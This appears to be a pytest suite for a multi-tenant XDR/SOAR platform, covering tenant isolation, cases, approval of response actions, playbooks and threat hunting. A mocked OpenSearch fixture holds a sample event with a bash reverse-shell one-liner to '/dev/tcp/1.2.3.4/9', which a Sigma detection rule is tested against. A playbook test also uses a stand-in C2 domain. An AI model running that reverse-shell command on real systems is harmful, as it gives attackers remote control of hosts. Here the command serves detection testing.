"""Fase 4: multi-tenant, casos, SOAR (ações de resposta e playbooks) e hunting."""

import json

import httpx
import pytest

from libs.common.config import get_settings
from libs.detection.ioc import IOCEntry, IOCIndex
from libs.detection.sigma_engine import SigmaEngine
from libs.events.bus import TOPIC_RAW_EVENTS
from libs.soar.playbooks import PlaybookRunner, load_playbooks
from libs.storage.db import SessionLocal
from libs.storage.models import IOC, Case, ResponseAction
from services.worker import worker
from tests.conftest import login

PW = "senha-do-tenant-123"


@pytest.fixture(scope="module")
def tenant_b(client, admin_headers):
    r = client.post(
        "/tenants",
        json={"slug": "acme", "name": "ACME", "admin_username": "acme-admin", "admin_password": PW},
        headers=admin_headers,
    )
    assert r.status_code == 201, r.text
    return {"id": r.json()["id"], "headers": login(client, "acme-admin", PW)}


def test_only_superuser_manages_tenants(client, tenant_b):
    assert client.get("/tenants", headers=tenant_b["headers"]).status_code == 403
    body = {"slug": "x", "name": "X", "admin_username": "xx-admin", "admin_password": PW}
    assert client.post("/tenants", json=body, headers=tenant_b["headers"]).status_code == 403


def test_tenant_isolation(client, admin_headers, tenant_b):
    hb = tenant_b["headers"]
    client.post("/iocs", json={"value": "203.0.113.200", "type": "ip"}, headers=admin_headers)
    client.post("/alerts", json={"title": "só do default", "severity": "low", "risk_score": 10}, headers=admin_headers)
    # IOC global (de feed) aparece para todos.
    with SessionLocal() as db:
        db.add(IOC(value="global.example", type="domain", confidence=60, source="otx", tenant_id=None))
        db.commit()
    b_iocs = {i["value"] for i in client.get("/iocs", headers=hb).json()}
    assert "global.example" in b_iocs and "203.0.113.200" not in b_iocs
    assert all(a["title"] != "só do default" for a in client.get("/alerts", headers=hb).json())
    # O mesmo valor pode existir como IOC em tenants diferentes.
    assert client.post("/iocs", json={"value": "203.0.113.200", "type": "ip"}, headers=hb).status_code == 201
    # Admin de tenant não cria usuário em outro tenant.
    user = {"username": "intruso", "password": PW, "role": "viewer", "tenant_id": 1}
    assert client.post("/auth/users", json=user, headers=hb).status_code == 403
    assert all(e["user"] == "acme-admin" for e in client.get("/audit", headers=hb).json())


def test_agent_id_cannot_be_hijacked(client, admin_headers, tenant_b):
    agent = {"id": "ag-shared", "hostname": "h", "os": "linux"}
    assert client.post("/agents", json=agent, headers=admin_headers).status_code == 201
    assert client.post("/agents", json=agent, headers=tenant_b["headers"]).status_code == 409


def test_event_tenant_comes_from_token(client, tenant_b):
    bus = client.app.state.bus
    list(bus.consume(TOPIC_RAW_EVENTS, "t"))
    ev = {"agent_id": "b1", "event_type": "dns", "domain": "x.example", "tenant_id": 1}
    client.post("/events", json=[ev], headers=tenant_b["headers"])
    [msg] = list(bus.consume(TOPIC_RAW_EVENTS, "t"))
    assert msg["tenant_id"] == tenant_b["id"]


def test_case_lifecycle(client, admin_headers, tenant_b):
    a1 = client.post(
        "/alerts", json={"title": "a1", "severity": "high", "risk_score": 70}, headers=admin_headers
    ).json()
    case = client.post("/cases", json={"title": "Investigação", "alert_ids": [a1["id"]]}, headers=admin_headers).json()
    client.post(f"/cases/{case['id']}/comments", json={"body": "começando"}, headers=admin_headers)
    detail = client.get(f"/cases/{case['id']}", headers=admin_headers).json()
    assert [a["id"] for a in detail["alerts"]] == [a1["id"]] and detail["alerts"][0]["status"] == "acknowledged"
    assert detail["comments"][0]["body"] == "começando"
    r = client.patch(f"/cases/{case['id']}", json={"status": "closed"}, headers=admin_headers).json()
    assert r["status"] == "closed" and r["closed_at"]
    assert client.get(f"/cases/{case['id']}", headers=admin_headers).json()["alerts"][0]["status"] == "closed"
    # Outro tenant não vê nem vincula.
    assert client.get(f"/cases/{case['id']}", headers=tenant_b["headers"]).status_code == 404
    other = client.post("/cases", json={"title": "B"}, headers=tenant_b["headers"]).json()
    r = client.post(f"/cases/{other['id']}/alerts", json={"alert_ids": [a1["id"]]}, headers=tenant_b["headers"])
    assert r.status_code == 404


def test_response_action_flow(client, admin_headers):
    client.post("/agents", json={"id": "ag-resp", "hostname": "h", "os": "linux"}, headers=admin_headers)
    client.post(
        "/auth/users", json={"username": "ana-analyst", "password": PW, "role": "analyst"}, headers=admin_headers
    )
    analyst = login(client, "ana-analyst", PW)
    body = {"agent_id": "ag-resp", "action": "kill_process", "params": {"pid": 4242}}
    a = client.post("/response/actions", json=body, headers=analyst).json()
    assert a["status"] == "awaiting_approval"
    assert client.get("/response/agent/ag-resp/pending", headers=analyst).json() == []
    assert client.post(f"/response/actions/{a['id']}/approve", headers=analyst).status_code == 403
    assert client.post(f"/response/actions/{a['id']}/approve", headers=admin_headers).json()["status"] == "pending"
    [sent] = client.get("/response/agent/ag-resp/pending", headers=analyst).json()
    assert sent["status"] == "sent" and sent["params"] == {"pid": 4242}
    done = client.post(f"/response/actions/{a['id']}/result", json={"success": True, "output": "ok"}, headers=analyst)
    assert done.json()["status"] == "done"
    bad = {"agent_id": "ag-resp", "action": "kill_process", "params": {}}
    assert client.post("/response/actions", json=bad, headers=analyst).status_code == 422
    missing = {"agent_id": "nao-existe", "action": "isolate_host"}
    assert client.post("/response/actions", json=missing, headers=analyst).status_code == 404


def test_playbooks_listed(client, admin_headers):
    names = {p["name"] for p in client.get("/playbooks", headers=admin_headers).json()}
    assert {"Malware crítico no endpoint", "Matar processo suspeito", "Bloquear C2 visto pelo IDS"} <= names


def test_worker_runs_playbooks(client):
    hooks = []
    http = httpx.Client(
        transport=httpx.MockTransport(lambda r: hooks.append(json.loads(r.content)) or httpx.Response(200))
    )
    runner = PlaybookRunner(load_playbooks("rules/playbooks"), http, default_webhook="https://hooks.test/xdr")
    msg = {
        "agent_id": "ag-pb",
        "tenant_id": 1,
        "host": "ws-pb",
        "event_type": "network",
        "remote_ip": "198.51.100.66",
        "domain": "c2.evil.example",
    }
    iocs = IOCIndex([IOCEntry("198.51.100.66", "ip", 95, "teste")])
    det = worker.handle(msg, iocs, SigmaEngine("rules/sigma"), client.app.state.bus, get_settings(), [], runner)
    assert det.severity == "critical"
    with SessionLocal() as db:
        case = db.query(Case).filter(Case.created_by == "playbook:Malware crítico no endpoint").one()
        action = db.query(ResponseAction).filter_by(agent_id="ag-pb").one()
        assert (action.action, action.status, action.case_id) == ("isolate_host", "awaiting_approval", case.id)
        blocked = {(i.type, i.value) for i in db.query(IOC).filter(IOC.source.like("playbook:%"))}
        assert ("domain", "c2.evil.example") in blocked
    assert len(hooks) == 2 and hooks[0]["case_id"] == case.id


class FakeOpenSearch:
    def __init__(self, docs):
        self.docs, self.requests = docs, []

    def __call__(self, req: httpx.Request):
        body = json.loads(req.content) if req.content else {}
        self.requests.append((req.url.path, body))
        if "search_after" in body:
            return httpx.Response(200, json={"hits": {"hits": []}})
        hits = [{"_source": d, "sort": [i]} for i, d in enumerate(self.docs)]
        return httpx.Response(200, json={"hits": {"total": {"value": len(hits)}, "hits": hits}})


@pytest.fixture
def opensearch(client, monkeypatch):
    fake = FakeOpenSearch(
        [
            {
                "event_id": "1",
                "agent_id": "a",
                "event_type": "process",
                "command_line": "bash -i >& /dev/tcp/1.2.3.4/9 0>&1",
            },
            {"event_id": "2", "agent_id": "a", "event_type": "process", "command_line": "ls -la"},
        ]
    )
    monkeypatch.setattr(get_settings(), "opensearch_url", "http://os.test:9200")
    original = client.app.state.http
    client.app.state.http = httpx.Client(transport=httpx.MockTransport(fake))
    yield fake
    client.app.state.http = original


def test_hunt_query_is_scoped_to_tenant(client, tenant_b, opensearch):
    r = client.post("/hunt/query", json={"query": "process:bash"}, headers=tenant_b["headers"])
    assert r.status_code == 200 and r.json()["total"] == 2
    path, body = opensearch.requests[-1]
    assert path == f"/xdr-events-{tenant_b['id']}/_search"
    assert body["query"]["bool"]["must"][0]["query_string"]["query"] == "process:bash"


def test_hunt_sigma_retroactive_and_saved(client, admin_headers, opensearch):
    rule = open("rules/sigma/linux/proc_creation_reverse_shell.yml").read()
    r = client.post("/hunt/sigma", json={"rule": rule}, headers=admin_headers).json()
    assert (r["scanned"], r["total"]) == (2, 1) and r["events"][0]["event_id"] == "1"
    saved = client.post(
        "/hunt/saved", json={"name": "rev shell", "kind": "sigma", "query": rule}, headers=admin_headers
    )
    assert saved.status_code == 201
    run = client.post(f"/hunt/saved/{saved.json()['id']}/run", headers=admin_headers).json()
    assert run["total"] == 1
    bad = client.post("/hunt/saved", json={"name": "x", "kind": "sigma", "query": "nao: sigma"}, headers=admin_headers)
    assert bad.status_code == 422


def test_hunt_requires_opensearch(client, admin_headers):
    assert client.post("/hunt/query", json={"query": "*"}, headers=admin_headers).status_code == 503
